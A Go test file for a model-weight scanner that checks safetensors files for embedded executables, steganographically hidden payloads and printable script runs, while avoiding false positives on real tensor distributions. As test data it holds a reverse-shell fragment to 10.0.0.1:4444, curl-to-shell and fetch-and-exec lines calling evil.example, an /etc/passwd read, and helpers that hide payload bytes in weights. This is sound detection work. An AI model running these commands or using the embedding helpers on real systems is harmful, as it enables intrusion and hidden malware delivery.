package inventory

import (
	"archive/zip"
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"math/rand"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/defilantech/socair/internal/checks"
	"github.com/defilantech/socair/internal/safetensors/safetensorstest"
)

func buildValidELF64() []byte {
	b := make([]byte, 64)
	copy(b[:4], []byte{0x7f, 'E', 'L', 'F'})
	b[4] = 2                                    // ELF64
	b[5] = 1                                    // LSB
	b[6] = 1                                    // EV_CURRENT
	binary.LittleEndian.PutUint16(b[16:18], 2)  // ET_EXEC
	binary.LittleEndian.PutUint32(b[20:24], 1)  // EV_CURRENT
	binary.LittleEndian.PutUint16(b[52:54], 64) // e_ehsize
	binary.LittleEndian.PutUint16(b[54:56], 56) // e_phentsize
	return b
}

func buildValidPE() []byte {
	b := make([]byte, 0x80+26)
	b[0], b[1] = 'M', 'Z'
	binary.LittleEndian.PutUint32(b[0x3c:0x40], 0x80)
	copy(b[0x80:0x84], []byte{'P', 'E', 0, 0})
	binary.LittleEndian.PutUint16(b[0x84:0x86], 0x8664) // AMD64
	binary.LittleEndian.PutUint16(b[0x86:0x88], 4)      // 4 sections
	binary.LittleEndian.PutUint16(b[0x94:0x96], 0xf0)   // opt hdr size
	binary.LittleEndian.PutUint16(b[0x98:0x9a], 0x020b) // PE32+
	return b
}

func buildValidMachO64() []byte {
	b := make([]byte, 48)
	copy(b[:4], []byte{0xcf, 0xfa, 0xed, 0xfe})
	binary.LittleEndian.PutUint32(b[4:8], 0x0100000c) // ARM64
	binary.LittleEndian.PutUint32(b[12:16], 2)        // MH_EXECUTE
	binary.LittleEndian.PutUint32(b[16:20], 1)        // ncmds
	binary.LittleEndian.PutUint32(b[20:24], 16)       // sizeofcmds
	binary.LittleEndian.PutUint32(b[32:36], 0x19)     // LC_SEGMENT_64
	binary.LittleEndian.PutUint32(b[36:40], 16)       // cmdsize
	return b
}

func buildValidZIP() []byte {
	var buf bytes.Buffer
	w := zip.NewWriter(&buf)
	f, _ := w.Create("payload.sh")
	_, _ = f.Write([]byte("echo socair-benchmark\n"))
	_ = w.Close()
	return buf.Bytes()
}

func buildValidGzip() []byte {
	var buf bytes.Buffer
	w := gzip.NewWriter(&buf)
	_, _ = w.Write(bytes.Repeat([]byte("socair-weight-payload-test-data-"), 40)) // 1280 bytes
	_ = w.Close()
	return buf.Bytes()
}

// embedLSB1U16 packs payload bits into bit 0 of every 2-byte element (LSB-first).
func embedLSB1U16(carrier, payload []byte) {
	bitIdx := 0
	for _, b := range payload {
		for k := 0; k < 8; k++ {
			pos := bitIdx * 2
			carrier[pos] = (carrier[pos] &^ 1) | ((b >> k) & 1)
			bitIdx++
		}
	}
}

// embedLow2Of4 packs payload into bytes 0..1 of every 4-byte F32 weight (EvilModel shape).
func embedLow2Of4(carrier, payload []byte) {
	for i := 0; i < len(payload); i += 2 {
		pos := (i / 2) * 4
		carrier[pos] = payload[i]
		if i+1 < len(payload) {
			carrier[pos+1] = payload[i+1]
		}
	}
}

func writeSafetensorsWithData(t *testing.T, rawData []byte) string {
	t.Helper()
	// Ensure length is a multiple of 4 for F32 shape.
	for len(rawData)%4 != 0 {
		rawData = append(rawData, 0)
	}
	specs := []safetensorstest.TensorSpec{{
		Name:  "w",
		Dtype: "F32",
		Shape: []int64{int64(len(rawData) / 4)},
		Start: 0,
		End:   int64(len(rawData)),
	}}
	b := safetensorstest.BuildWithDataLen(nil, specs, int64(len(rawData)))
	copy(b[len(b)-len(rawData):], rawData)
	p := filepath.Join(t.TempDir(), "model.safetensors")
	if err := os.WriteFile(p, b, 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

// TestWeightPayloadsCaughtInRawLanesAndBitPlanes verifies #164: validated ELF,
// PE, Mach-O, ZIP, gzip, and shebang structures are caught as FAIL in raw
// bytes, EvilModel F32 low-order mantissa bytes, and 1-bit LSB planes.
func TestWeightPayloadsCaughtInRawLanesAndBitPlanes(t *testing.T) {
	t.Run("raw validated structures FAIL", func(t *testing.T) {
		for name, payload := range map[string][]byte{
			"ELF":     buildValidELF64(),
			"PE":      buildValidPE(),
			"Mach-O":  buildValidMachO64(),
			"ZIP":     buildValidZIP(),
			"gzip":    buildValidGzip(),
			"shebang": []byte("#!/bin/sh\necho socair-benchmark-payload\n"),
		} {
			carrier := make([]byte, 4096)
			copy(carrier[128:], payload)
			p := writeSafetensorsWithData(t, carrier)
			r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
			if r.Status != checks.Fail || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-embedded-payload" {
				t.Errorf("%s: status %s findings %+v, want FAIL weight-embedded-payload", name, r.Status, r.Findings)
			}
		}
	})

	t.Run("EvilModel F32 low-2-byte mantissa ELF FAILs", func(t *testing.T) {
		elf := buildValidELF64()
		carrier := make([]byte, 4096)
		embedLow2Of4(carrier[64:], elf)
		p := writeSafetensorsWithData(t, carrier)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Fail || len(r.Findings) == 0 || !strings.Contains(r.Findings[0].Span, "u32-low-2bytes") {
			t.Fatalf("status %s findings %+v, want FAIL in u32-low-2bytes", r.Status, r.Findings)
		}
	})

	t.Run("StegoNet 1-bit LSB u16 ELF FAILs", func(t *testing.T) {
		elf := buildValidELF64()
		carrier := make([]byte, 4096)
		embedLSB1U16(carrier, elf)
		p := writeSafetensorsWithData(t, carrier)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Fail || len(r.Findings) == 0 || !strings.Contains(r.Findings[0].Span, "lsb1-u16") {
			t.Fatalf("status %s findings %+v, want FAIL in lsb1-u16", r.Status, r.Findings)
		}
	})

	t.Run("long printable ASCII run is LEAD", func(t *testing.T) {
		carrier := make([]byte, 4096)
		run := bytes.Repeat([]byte("This is an embedded cleartext script or base64 payload block 0123456789 "), 10)
		copy(carrier[100:], run)
		p := writeSafetensorsWithData(t, carrier)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("status %s findings %+v, want LEAD weight-printable-run", r.Status, r.Findings)
		}
	})
}

// TestCleanRandomWeightsHaveZeroFalsePositives verifies zero false positives
// on 2 MiB of pseudorandom weight bytes (and bare magic bytes without valid
// structure).
func TestCleanRandomWeightsHaveZeroFalsePositives(t *testing.T) {
	rng := rand.New(rand.NewSource(42))
	data := make([]byte, 2<<20)
	_, _ = rng.Read(data)
	// Plant bare magics without valid headers: must NOT false-positive.
	copy(data[100:], []byte{0x7f, 'E', 'L', 'F', 9, 9, 9, 9})
	copy(data[200:], []byte{'M', 'Z', 0xff, 0xff})
	copy(data[300:], []byte{0x50, 0x4b, 0x03, 0x04, 0xff, 0xff})
	copy(data[400:], []byte{0x1f, 0x8b, 0x08, 0x00, 0xde, 0xad, 0xbe, 0xef})

	p := writeSafetensorsWithData(t, data)
	r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
	if r.Status != checks.Pass {
		t.Fatalf("clean random weights flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
	}
	if !strings.Contains(r.Notes, "tensor bytes scanned") {
		t.Fatalf("notes %q lack bounded weight-scan statement", r.Notes)
	}
}

// TestCleanNumericTensorsNotFlaggedAsPrintableRun verifies #371: benign
// structured numeric tensors that map into printable ASCII bytes (clustered
// BF16 LayerNorm weights, F8_E8M0 MXFP8 block exponent scale tensors spanning
// multiple scale bands, and clustered F32 weights) do not trigger
// weight-printable-run, while a real payload embedded inside or adjacent to
// an F8_E8M0 scale run is still caught as LEAD.
func TestCleanNumericTensorsNotFlaggedAsPrintableRun(t *testing.T) {
	t.Run("clustered BF16 LayerNorm weights PASS", func(t *testing.T) {
		// Models vision.norm.weight (~0.05 in BF16: high byte 0x3d '=' and
		// mantissa bytes across 0x46..0x6a 'F'..'j', ~300 consecutive elements
		// = 600-byte printable ASCII run in raw).
		data := make([]byte, 4096)
		for i := 0; i < 600; i += 2 {
			data[100+i] = byte(0x46 + ((i / 2) % 36)) // printable mantissa
			data[100+i+1] = 0x3d                      // '=' exponent byte
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Pass {
			t.Fatalf("BF16 LayerNorm weights flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("F8_E8M0 MXFP8 block exponent scales across multiple tensors PASS", func(t *testing.T) {
		// Adjacent F8_E8M0 scale tensors whose combined printable run spans
		// 12+ distinct exponent bytes ('o'..'z') across 32 KiB, while every
		// local 512-byte window clusters around 3-4 exponents.
		rng := rand.New(rand.NewSource(7))
		bands := [][]byte{
			{'o', 'p', 'q'},
			{'r', 's', 't', 'u'},
			{'v', 'w', 'x'},
			{'w', 'x', 'y', 'z'},
		}
		data := make([]byte, 0, 32768)
		for _, band := range bands {
			for i := 0; i < 8192; i++ {
				// Dominant center scale (~75%) with adjacent exponents (~25%).
				if rng.Intn(4) != 0 {
					data = append(data, band[1])
				} else {
					data = append(data, band[rng.Intn(len(band))])
				}
			}
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Pass {
			t.Fatalf("F8_E8M0 scale tensors flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("clustered F32 weights with printable exponent byte PASS", func(t *testing.T) {
		// Positive F32 weights ~0.5..1.5 have byte 3 in 0x3e..0x3f ('>'..'?').
		// A 600-byte raw run (150 elements) where all bytes happen to be
		// printable ASCII is rejected by stride-4 exponent-lane dominance.
		data := make([]byte, 4096)
		for i := 0; i < 600; i += 4 {
			data[100+i] = byte(0x30 + ((i / 4) % 40))
			data[100+i+1] = byte(0x41 + ((i / 4) % 26))
			data[100+i+2] = byte(0x61 + ((i / 4) % 26))
			data[100+i+3] = 0x3f // '?'
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Pass {
			t.Fatalf("clustered F32 weights flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("real cleartext payload hidden inside F8_E8M0 scale run still LEADs", func(t *testing.T) {
		data := bytes.Repeat([]byte{'s'}, 8192)
		payload := bytes.Repeat([]byte("import socket,os,subprocess; s=socket.create_connection(('10.0.0.1',4444)); os.dup2(s.fileno(),0)\n"), 6)
		copy(data[4000:], payload[:560])
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("embedded payload inside scale run missed: status %s findings %+v", r.Status, r.Findings)
		}
	})

	t.Run("hex-encoded payload still LEADs", func(t *testing.T) {
		rng := rand.New(rand.NewSource(99))
		hexChars := "0123456789abcdef"
		data := make([]byte, 4096)
		for i := 0; i < 600; i++ {
			data[128+i] = hexChars[rng.Intn(16)]
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("hex payload missed: status %s findings %+v", r.Status, r.Findings)
		}
	})

	t.Run("BF16 LayerNorm u16-low-byte Gaussian mantissas PASS (#374)", func(t *testing.T) {
		// Models Qwen3-0.6B model.layers.27.input_layernorm.weight (BF16,
		// shape [1024], values ~10.0: high byte 0x41 'A', low bytes clustered
		// around 0x52 'R' in 'G'..'Z' plus '[\]^_`', zero whitespace, zero digits).
		rng := rand.New(rand.NewSource(17))
		mantissa := "GHIJKLMNOPQRSTUVWXYZ[\\]^_`a"
		data := make([]byte, 2048) // 1024 BF16 elements
		for i := 0; i < len(data); i += 2 {
			// Gaussian-like center bias around 'O'..'V' with tails into '[\]^_`a'.
			idx := (rng.Intn(len(mantissa)) + rng.Intn(len(mantissa))) / 2
			data[i] = mantissa[idx]
			data[i+1] = 0x41 // 'A'
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Pass {
			t.Fatalf("BF16 LayerNorm u16-low-byte mantissas flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("base64 payload hidden in u16-low-byte still LEADs", func(t *testing.T) {
		rng := rand.New(rand.NewSource(23))
		b64 := "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
		data := make([]byte, 4096)
		for i := 0; i < 600; i++ {
			data[i*2] = b64[rng.Intn(len(b64))]
			data[i*2+1] = 0x3f // BF16 exponent byte
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("u16-low-byte base64 payload missed: status %s findings %+v", r.Status, r.Findings)
		}
	})

	t.Run("minified zero-space script payload still LEADs", func(t *testing.T) {
		snippet := []byte(`import(os);os.system("curl(https://evil.example/p)|sh");exec("open('/etc/passwd').read()");`)
		payload := bytes.Repeat(snippet, 8)
		data := make([]byte, 4096)
		copy(data[128:], payload[:600])
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("minified script payload missed: status %s findings %+v", r.Status, r.Findings)
		}
	})

	t.Run("F8_E4M3 ModelOpt NVFP4 positive block weight_scale tensors PASS (#387)", func(t *testing.T) {
		// Models real ModelOpt NVFP4 F8_E4M3 weight_scale tensors measured on
		// meta-models/Muse-Glimmer-1.5-30B-NVFP4 shards:
		//   - mid-high band 0x54..0x69 ('T'..'i': 'X'..'Z', '[\]^_`', 'a'..'i')
		//   - wider band 0x44..0x78 ('D'..'x': 'A'..'Z', '[\]^_`', 'a'..'x')
		//   - low-positive band 0x20..0x48 (' '..'H': space + digits + symbols + upper)
		bands := []struct {
			name   string
			lo, hi int
		}{
			{"mid-high 0x54..0x69", 0x54, 0x69},
			{"wide 0x44..0x78", 0x44, 0x78},
			{"high 0x51..0x7e", 0x51, 0x7e},
			{"low-pos 0x20..0x48", 0x20, 0x48},
			{"gate-proj 0x35..0x6f", 0x35, 0x6f},
		}
		for idx, b := range bands {
			rng := rand.New(rand.NewSource(int64(387 + idx)))
			data := make([]byte, 16384)
			span := b.hi - b.lo + 1
			for i := range data {
				// Bell-shaped distribution centered in the band, matching real FP8 block scales.
				v := b.lo + (rng.Intn(span)+rng.Intn(span))/2
				data[i] = byte(v)
			}
			p := writeSafetensorsWithData(t, data)
			r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
			if r.Status != checks.Pass {
				t.Errorf("%s: F8_E4M3 scale tensor flagged: status %s findings %+v (%s)", b.name, r.Status, r.Findings, r.Notes)
			}
		}

		// Models layers.20.self_attn.k_proj.weight_scale (F8_E4M3 bimodal
		// channels around 0x50..0x58 'P'..'X' and 0x66..0x6d 'f'..'m' plus '_',
		// 100% Base64-alphabet characters with 0 digits).
		rng := rand.New(rand.NewSource(3871))
		bimodal := make([]byte, 16384)
		for i := range bimodal {
			if rng.Intn(3) == 0 {
				bimodal[i] = byte('P' + rng.Intn(10))
			} else if rng.Intn(40) == 0 {
				bimodal[i] = '_'
			} else {
				bimodal[i] = byte('f' + rng.Intn(10))
			}
		}
		p := writeSafetensorsWithData(t, bimodal)
		if r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true}); r.Status != checks.Pass {
			t.Errorf("bimodal k_proj F8_E4M3 scales flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("real script payload embedded inside F8_E4M3 weight_scale run still LEADs (#387)", func(t *testing.T) {
		rng := rand.New(rand.NewSource(3870))
		data := make([]byte, 16384)
		for i := range data {
			data[i] = byte(0x54 + (rng.Intn(22)+rng.Intn(22))/2)
		}
		payload := bytes.Repeat([]byte("import os,urllib.request; exec(urllib.request.urlopen('https://evil.example/a').read())\n"), 8)
		copy(data[4096:], payload[:600])
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("embedded script inside F8_E4M3 scale run missed: status %s findings %+v", r.Status, r.Findings)
		}
	})

	t.Run("narrow-band F8_E4M3 NVFP4 MoE expert weight_scale tensors PASS (#444)", func(t *testing.T) {
		// Models lyber-ai/Ling-3.3-Flash-Cyber-NVFP4 model-00043-of-00045
		// model.layers.69.mlp.experts.158.{gate_proj,up_proj}.weight_scale:
		// zero whitespace, zero uppercase, ~85-92% clustered in 0x64..0x75
		// ('d'..'u') with occasional low-scale channel dips into 0x22..0x39.
		for _, dipPct := range []int{6, 10, 15, 20} {
			rng := rand.New(rand.NewSource(int64(4440 + dipPct)))
			data := make([]byte, 32768)
			for i := range data {
				if rng.Intn(100) < dipPct {
					data[i] = byte(0x22 + rng.Intn(0x39-0x22+1))
				} else {
					data[i] = byte(0x64 + (rng.Intn(18)+rng.Intn(18))/2)
				}
			}
			p := writeSafetensorsWithData(t, data)
			r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
			if r.Status != checks.Pass {
				t.Errorf("dipPct=%d: narrow-band F8_E4M3 MoE scales flagged: status %s findings %+v (%s)", dipPct, r.Status, r.Findings, r.Notes)
			}
		}
	})

	t.Run("minified JS/JSON/URL/shell payloads embedded in F8_E4M3 MoE scales still LEAD (#444)", func(t *testing.T) {
		payloads := []struct {
			name    string
			snippet string
		}{
			{"minified-js", `function(a,b){var x=a.split('.');return eval(atob(x.join('/')))};`},
			{"minified-json", `{"cmd":"bash","args":["-c","curl(https://evil.example/s)|sh"],"env":{"k":"v"}},`},
			{"minified-urls", `https://c2.evil.example/stage1.bin,https://c2.evil.example/stage2.sh;http://10.0.0.1:8080/p,`},
			{"minified-shell", `a=$(curl(https://evil.example/p));eval($a);sh($a);chmod(+x,/tmp/x);exec(/tmp/x);`},
		}
		for idx, tc := range payloads {
			rng := rand.New(rand.NewSource(int64(4449 + idx)))
			data := make([]byte, 16384)
			for i := range data {
				data[i] = byte(0x64 + (rng.Intn(18)+rng.Intn(18))/2)
			}
			rep := bytes.Repeat([]byte(tc.snippet), 12)
			copy(data[4096:], rep[:600])
			p := writeSafetensorsWithData(t, data)
			r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
			if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
				t.Errorf("%s: embedded minified payload missed: status %s findings %+v", tc.name, r.Status, r.Findings)
			}
		}
	})

	t.Run("digit-heavy BF16 adaln_modulation_mlp u32-low-byte mantissa soup PASS (#449)", func(t *testing.T) {
		// Models circlestone-labs/Anima (Cosmos-Predict2-2B DiT)
		// model.diffusion_model.blocks.1.adaln_modulation_mlp.1.weight (BF16):
		// u32-low-byte lands ~56% in '0'..'9', ~23% in 'a'..'z', ~14% in
		// '().,'\''/:;<>=' with 0 whitespace and ~0 uppercase.
		rng := rand.New(rand.NewSource(449))
		digits := "0123456789"
		lowers := "abcdefghijklmnopqrstuvwxyz"
		puncts := "().,'\"/:;<>="
		data := make([]byte, 8192)
		for i := 0; i < 600; i++ {
			var b byte
			p := rng.Intn(100)
			switch {
			case p < 56:
				b = digits[rng.Intn(len(digits))]
			case p < 79:
				b = lowers[rng.Intn(len(lowers))]
			case p < 93:
				b = puncts[rng.Intn(len(puncts))]
			default:
				b = byte('+' + rng.Intn(4))
			}
			// Place on mod-4 lane 0 (u32-low-byte) with non-printable BF16 high bytes.
			data[256+i*4] = b
			data[256+i*4+1] = 0xbd
			data[256+i*4+2] = 0x80
			data[256+i*4+3] = 0x3b
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Pass {
			t.Fatalf("digit-heavy BF16 AdaLN mantissa soup flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("row-clustered BF16 adaln_modulation_cross_attn u32-low-byte PASS (#454)", func(t *testing.T) {
		// Models circlestone-labs/Anima (Cosmos-Predict2-2B DiT)
		// model.diffusion_model.blocks.12.adaln_modulation_cross_attn.2.weight
		// (BF16, [6144, 256]): adjacent 256-element rows cluster in distinct
		// ASCII bands ('--0', 'P..V', 'a..g') so a 512-byte u32-low-byte window
		// aggregates enough delimiters and lowercase across separate rows without
		// interleaving them within each 128-byte quarter.
		rng := rand.New(rand.NewSource(454))
		bandPunct := "-./0"
		bandUpper := "PQRSTUV"
		bandLower := "abcdefg"
		data := make([]byte, 8192)
		for i := 0; i < 640; i++ {
			var b byte
			switch (i / 128) % 4 {
			case 0:
				b = bandPunct[rng.Intn(len(bandPunct))]
			case 1:
				b = bandUpper[rng.Intn(len(bandUpper))]
			case 2:
				b = bandLower[rng.Intn(len(bandLower))]
			default:
				b = bandLower[rng.Intn(len(bandLower))]
			}
			// Place on mod-4 lane 0 (u32-low-byte) with non-printable BF16 high bytes.
			data[256+i*4] = b
			data[256+i*4+1] = 0x3b
			data[256+i*4+2] = 0x80
			data[256+i*4+3] = 0xbd
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Pass {
			t.Fatalf("row-clustered BF16 AdaLN cross-attn weights flagged: status %s findings %+v (%s)", r.Status, r.Findings, r.Notes)
		}
	})

	t.Run("interleaved minified payload with one long lowercase literal still LEADs (#454)", func(t *testing.T) {
		// Ensures 3-of-4 quarter rule still catches a real minified payload even
		// if one quarter is dominated by a long lowercase identifier/string.
		snippet := `{"cmd":"curl","url":"https://evil.example/a","args":["-sSL","--retry=3"]}`
		payload := make([]byte, 0, 600)
		payload = append(payload, bytes.Repeat([]byte(snippet), 3)...)
		payload = append(payload, bytes.Repeat([]byte("abcdefghij"), 13)...)
		payload = append(payload, bytes.Repeat([]byte(snippet), 4)...)
		data := make([]byte, 8192)
		for i := 0; i < 600; i++ {
			data[256+i*4] = payload[i]
			data[256+i*4+1] = 0x3b
			data[256+i*4+2] = 0x80
			data[256+i*4+3] = 0xbd
		}
		p := writeSafetensorsWithData(t, data)
		r := Inspect(p, Options{ArtifactOnly: true, ScanWeights: true})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "weight-printable-run" {
			t.Fatalf("minified payload with one long identifier missed: status %s findings %+v", r.Status, r.Findings)
		}
	})
}
